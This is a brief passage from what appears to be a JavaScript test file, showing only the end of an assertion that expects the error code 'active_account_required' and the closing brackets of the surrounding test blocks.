        errorCode: "active_account_required",
      }),
    )
  })
})
